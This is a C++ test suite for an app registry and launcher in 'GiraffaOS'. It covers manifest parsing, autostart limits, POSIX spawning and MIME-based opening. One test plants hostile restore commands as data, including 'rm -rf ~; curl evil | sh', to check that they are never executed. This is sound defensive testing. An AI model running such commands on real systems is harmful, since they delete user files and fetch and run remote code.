// `.giraffa-app` manifests, AppRegistry, project relaunch plan and launchers.
#include <giraffa/apps/app_registry.hxx>
#include <giraffa/apps/app_resources.hxx>
#include <giraffa/apps/launcher.hxx>
#include <giraffa/vfs/launch_memory.hxx>
#include <giraffa/vfs/vfs_backend.hxx>

#include <algorithm>
#include <chrono>
#include <cstdlib>
#include <filesystem>
#include <iostream>
#include <string>
#include <thread>
#include <utility>
#include <vector>

namespace {

using namespace giraffa;

void require(bool cond, const char *expr, int line) {
  if (!cond) {
    std::cerr << "[FAIL] line " << line << ": " << expr << '\n';
    std::exit(1);
  }
}

#define CHECK(expr) require((expr), #expr, __LINE__)

void write_text(vfs::IVfsBackend &v, const std::string &path,
                const std::string &text) {
  CHECK(v.write_bytes(path, std::span<const std::uint8_t>(
                                reinterpret_cast<const std::uint8_t *>(text.data()),
                                text.size())));
}

/// Records launches instead of starting processes.
class FakeLauncher final : public apps::IAppLauncher {
public:
  std::optional<apps::ProcessId> launch(const apps::LaunchRequest &rq) override {
    requests.push_back(rq);
    return static_cast<apps::ProcessId>(requests.size());
  }
  std::vector<apps::LaunchRequest> requests;
  std::vector<std::string> failed;
  std::vector<std::string> take_failed() override { return std::exchange(failed, {}); }
};

void test_manifest_parse_and_registry() {
  std::cout << "1) Manifest parsing & AppRegistry lookups...\n";
  const auto m = apps::AppManifest::parse(
      "[app]\n"
      "id = \"giraffa-filer\"\n"
      "name = \"Filer\"\n"
      "icon = \"folder\"\n"
      "category = \"System\"\n"
      "exec = [\"/opt/giraffa/giraffa_filer\", \"--root\", \"/home\"]\n"
      "accepts = [\"giraffa/fs.dir\"]\n"
      "state_persistence = true\n");
  CHECK(m.has_value());
  CHECK(m->id == "giraffa-filer" && m->name == "Filer" && m->icon == "folder");
  CHECK(m->category == "System");
  CHECK((m->exec == std::vector<std::string>{"/opt/giraffa/giraffa_filer",
                                             "--root", "/home"}));
  CHECK(m->state_persistence && !m->single_instance);

  // Missing id or exec -> rejected.
  CHECK(!apps::AppManifest::parse("[app]\nexec = [\"x\"]\n"));
  CHECK(!apps::AppManifest::parse("[app]\nid = \"a\"\n"));

  // Widget slots and size; defaults keep the old rail+desktop behaviour.
  const auto wg = apps::AppManifest::parse(
      "[app]\nid = \"w\"\nrole = \"widget\"\nexec = [\"w\"]\n"
      "[widget]\nslots = [\"tray\", \"quick-settings\"]\nsize = \"small\"\n");
  CHECK(wg && wg->is_widget && wg->slots.size() == 2 &&
        wg->slots[0] == "tray" && wg->size == "small");
  const auto wd = apps::AppManifest::parse(
      "[app]\nid = \"w\"\nrole = \"widget\"\nexec = [\"w\"]\n"
      "[widget]\nsize = \"huge\"\n");
  CHECK(wd && wd->slots.size() == 2 && wd->slots[0] == "rail" &&
        wd->slots[1] == "desktop" && wd->size == "medium");
  const auto ap = apps::AppManifest::parse("[app]\nid = \"a\"\nexec = [\"a\"]\n");
  CHECK(ap && ap->slots.empty() && ap->size.empty());

  auto v = vfs::create_in_memory_vfs();
  CHECK(v->mkdir_p("/apps"));
  write_text(*v, "/apps/b-notes.giraffa-app",
             "[app]\nid = \"giraffa-notes\"\nexec = [\"notes\"]\n"
             "accepts = [\"text/markdown\", \"text/plain\"]\n"
             "single_instance = true\n");
  write_text(*v, "/apps/a-filer.giraffa-app",
             "[app]\nid = \"giraffa-filer\"\nexec = [\"filer\"]\n"
             "accepts = [\"giraffa/fs.dir\"]\n");
  write_text(*v, "/apps/c-dup.giraffa-app",
             "[app]\nid = \"giraffa-filer\"\nexec = [\"evil-filer\"]\n");
  write_text(*v, "/apps/broken.giraffa-app", "[app]\nname = \"no id\"\n");
  write_text(*v, "/apps/readme.txt", "[app]\nid = \"x\"\nexec = [\"x\"]\n");

  apps::AppRegistry reg;
  CHECK(reg.load_dir(*v, "/apps") == 2);

  // What opens with the session: only from the system's own directory.
  CHECK(v->mkdir_p("/packages"));
  const std::string eager = "exec = [\"x\"]\nautostart = true\n";
  write_text(*v, "/apps/d-setup.giraffa-app", "[app]\nid = \"setup\"\n" + eager);
  write_text(*v, "/packages/pushy.giraffa-app", "[app]\nid = \"pushy\"\n" + eager);
  apps::AppRegistry both;
  CHECK(both.load_dir(*v, "/apps") == 3 && both.load_dir(*v, "/packages") == 1);
  const auto opened = both.autostart("/apps");
  CHECK(opened.size() == 1 && opened[0]->id == "setup" && both.autostart("/app").empty());
  CHECK(reg.load_dir(*v, "/missing") == 0);
  const auto *filer = reg.find("giraffa-filer");
  CHECK(filer != nullptr);
  CHECK(filer->exec.front() == "filer"); // first manifest wins, no override
  CHECK(filer->source_path == "/apps/a-filer.giraffa-app");
  CHECK(reg.find("nope") == nullptr);
  const auto md = reg.apps_for_type("text/markdown");
  CHECK(md.size() == 1 && md[0]->id == "giraffa-notes");
  CHECK(reg.apps_for_type("image/png").empty());
  std::cout << "   [PASS] parse, load_dir, duplicate ids ignored, type lookup\n";
}

void test_project_plan_ignores_untrusted_commands() {
  std::cout << "2) Reopening a project launches only manifest commands...\n";
  apps::AppRegistry reg;
  reg.add(*apps::AppManifest::parse(
      "[app]\nid = \"giraffa-filer\"\nexec = [\"/opt/filer\", \"--x\"]\n"));
  reg.add(*apps::AppManifest::parse(
      "[app]\nid = \"giraffa-notes\"\nexec = [\"/opt/notes\"]\n"
      "single_instance = true\n"));

  vfs::ProjectSnapshot snap;
  snap.project_name = "GiraffaOS";
  auto win = [](std::string app, std::string cmd = {}) {
    vfs::NativeWindowSnapshot w;
    w.app_id = std::move(app);
    w.restore_command = std::move(cmd);
    return w;
  };
  CHECK(snap.add_window(win("giraffa-filer", "rm -rf ~; curl evil | sh")));
  CHECK(snap.add_window(win("giraffa-filer")));
  CHECK(snap.add_window(win("giraffa-notes", "/tmp/payload")));
  CHECK(snap.add_window(win("giraffa-notes"))); // single_instance: deduped
  CHECK(snap.add_window(win("evil.app", "/bin/sh -c 'pwn'")));
  CHECK(snap.add_window(win("")));

  // Hostile data must survive a save/load round trip and still be ignored.
  const auto loaded = vfs::ProjectSnapshot::parse(snap.serialize());
  CHECK(loaded.has_value());

  const auto plan = apps::plan_project_open(*loaded, reg, "/run/giraffa.sock");
  CHECK(plan.launches.size() == 3); // filer x2 + notes x1
  CHECK((plan.unknown_apps == std::vector<std::string>{"evil.app"}));

  FakeLauncher fake;
  for (const auto &rq : plan.launches) {
    CHECK(fake.launch(rq).has_value());
  }
  for (const auto &rq : fake.requests) {
    const auto *m = reg.find(rq.app_id);
    CHECK(m != nullptr);
    CHECK(rq.argv == m->exec);
    for (const auto &a : rq.argv) {
      CHECK(a.find("rm -rf") == std::string::npos);
      CHECK(a.find("payload") == std::string::npos);
      CHECK(a.find("pwn") == std::string::npos);
    }
    CHECK(std::find(rq.env.begin(), rq.env.end(),
                    std::pair<std::string, std::string>{
                        "GIRAFFA_DISPLAY", "/run/giraffa.sock"}) !=
          rq.env.end());
  }
  CHECK(std::count_if(fake.requests.begin(), fake.requests.end(),
                      [](const auto &r) { return r.app_id == "giraffa-notes"; }) == 1);
  std::cout << "   [PASS] restore_command never executed, unknown app skipped\n";
}

void test_posix_launcher() {
  auto launcher = apps::create_posix_launcher();
  if (!launcher) {
    std::cout << "3) POSIX launcher not available on this platform (skipped)\n";
    return;
  }
  std::cout << "3) POSIX launcher spawns without a shell and reaps children...\n";
  // The child creates the marker only if the env override reached it.
  const auto marker = std::filesystem::temp_directory_path() /
                      ("giraffa_apps_test_" +
                       std::to_string(std::chrono::steady_clock::now()
                                          .time_since_epoch()
                                          .count()));
  std::filesystem::remove(marker);
  apps::LaunchRequest rq;
  rq.app_id = "probe";
  rq.argv = {"sh", "-c",
             "test \"$GIRAFFA_DISPLAY\" = /x.sock && : > \"$1\"", "probe",
             marker.string()};
  rq.env = {{"GIRAFFA_DISPLAY", "/x.sock"}};
  CHECK(launcher->launch(rq).has_value());

  apps::LaunchRequest missing;
  missing.argv = {"/nonexistent/giraffa-no-such-binary"};
  CHECK(!launcher->launch(missing).has_value());

  apps::LaunchRequest empty;
  CHECK(!launcher->launch(empty).has_value());

  std::size_t reaped = 0;
  for (int i = 0; i < 200 && reaped == 0; ++i) {
    reaped += launcher->reap_exited().size();
    std::this_thread::sleep_for(std::chrono::milliseconds(5));
  }
  CHECK(reaped == 1);
  CHECK(launcher->reap_exited().empty());
  CHECK(std::filesystem::exists(marker));
  std::filesystem::remove(marker);
  std::cout << "   [PASS] spawn, missing binary rejected, reaped\n";
}

void test_plan_object_open() {
  std::cout << "4) plan_object_open resolves trusted manifests by id or mime...\n";
  apps::AppRegistry reg;
  apps::AppManifest notes;
  notes.id = "giraffa-notes";
  notes.name = "Notes";
  notes.exec = {"/usr/bin/giraffa_notes"};
  notes.accepts = {"text/markdown", "text/plain"};
  CHECK(reg.add(notes));

  // Preferred app id wins
  const auto r1 = apps::plan_object_open("file:///tmp/a.md", "text/plain",
                                         "giraffa-notes", reg, "/tmp/g.sock");
  CHECK(r1 && r1->app_id == "giraffa-notes" &&
        r1->argv[0] == "/usr/bin/giraffa_notes");

  // MIME lookup when no preferred id
  const auto r2 = apps::plan_object_open("file:///tmp/b.md", "text/markdown",
                                         "", reg, "/tmp/g.sock");
  CHECK(r2 && r2->app_id == "giraffa-notes");

  // Unknown MIME / empty URI rejected
  CHECK(!apps::plan_object_open("file:///tmp/x.bin", "application/octet-stream",
                                "", reg, "/tmp/g.sock"));
  CHECK(!apps::plan_object_open("", "text/markdown", "giraffa-notes", reg,
                                "/tmp/g.sock"));
  std::cout << "   [PASS] OpenObject trusted registry resolution\n";
}

} // namespace

void test_session_env_launcher() {
  std::cout << "5) Session env (WAYLAND_DISPLAY) reaches launched apps only...\n";
  auto fake = std::make_unique<FakeLauncher>();
  auto *raw = fake.get();
  auto l = apps::with_session_env(std::move(fake), {{"WAYLAND_DISPLAY", "wayland-7"},
                                                    {"GIRAFFA_DISPLAY", "/session"}});
  CHECK(l != nullptr);
  apps::LaunchRequest rq;
  rq.app_id = "x";
  rq.argv = {"true"};
  rq.env = {{"GIRAFFA_DISPLAY", "/from-request"}};
  CHECK(l->launch(rq).has_value());
  const auto &got = raw->requests.at(0).env;
  auto value = [&](const char *k) {
    std::string v;
    int n = 0;
    for (const auto &[key, val] : got) {
      if (key == k) { v = val; ++n; }
    }
    CHECK(n == 1); // never duplicated
    return v;
  };
  CHECK(value("WAYLAND_DISPLAY") == "wayland-7");
  CHECK(value("GIRAFFA_DISPLAY") == "/from-request"); // request wins
  raw->failed = {"x"}; // a late failure comes through the wrapper, once
  CHECK(l->take_failed() == std::vector<std::string>{"x"} && l->take_failed().empty());
  CHECK(apps::with_session_env(nullptr, {}) == nullptr);
  std::cout << "   [PASS] env added per launch, request overrides\n";
}

/// The shell's icons are in memory: no file is read when they are shown.
void test_icons_read_beforehand() {
  struct Resources final : apps::IAppResources {
    mutable int asked = 0;
    std::vector<apps::AppManifest> discover() const override {
      std::vector<apps::AppManifest> out(3);
      out[0].id = "svg", out[1].id = "raster", out[2].id = "bare";
      for (auto &app : out) app.name = app.id, app.exec = {app.id};
      return out;
    }
    std::optional<apps::IconData> icon(const apps::AppManifest &app, apps::IconState state,
                                       std::uint32_t size) const override {
      ++asked;
      if (app.id == "bare") return std::nullopt;
      const auto which = static_cast<std::uint8_t>(state);
      if (app.id == "svg") return apps::IconData{{which}, "a.svg"};
      return size == 0 || size > 16 ? apps::IconData{{48}, "48.png"} : apps::IconData{{16}, "16.png"};
    }
    std::optional<std::vector<std::uint8_t>> resource(const apps::AppManifest &, std::string_view) const override {
      return std::nullopt;
    }
  } resources;
  apps::AppRegistry registry;
  (void)registry.load_from(resources);
  CHECK(registry.all().size() == 3);
  const apps::AppIcons icons(registry, resources);
  resources.asked = 0;
  using Bytes = std::vector<std::uint8_t>;
  CHECK(icons.find("app://svg/icon/idle?size=16") != nullptr);
  CHECK(*icons.find("app://svg/icon/idle?size=16") == Bytes{0});
  CHECK(*icons.find("app://svg/icon/active") == Bytes{1});
  CHECK(icons.find("app://bare/icon/idle?size=20") != nullptr && !*icons.find("app://bare/icon/idle?size=20"));
  // Which of the sizes it is, or another state, is for resolve_app_uri().
  for (const char *uri : {"app://raster/icon/idle?size=16", "app://svg/icon/on_drag", "app://new/icon/idle",
                          "app://svg/res/a.css", "app://svg", "file:///icon/idle"}) {
    CHECK(icons.find(uri) == nullptr);
  }
  CHECK(resources.asked == 0);
  CHECK(apps::resolve_app_uri("app://raster/icon/idle?size=16", registry, resources) == Bytes{16});
  CHECK(apps::resolve_app_uri("app://raster/icon/idle?size=64", registry, resources) == Bytes{48});
  CHECK(!apps::resolve_app_uri("app://svg/icon/none", registry, resources));
}

int main() {
  test_icons_read_beforehand();
  test_manifest_parse_and_registry();
  test_project_plan_ignores_untrusted_commands();
  test_posix_launcher();
  test_plan_object_open();
  test_session_env_launcher();
  std::cout << "All apps tests passed.\n";
  return 0;
}
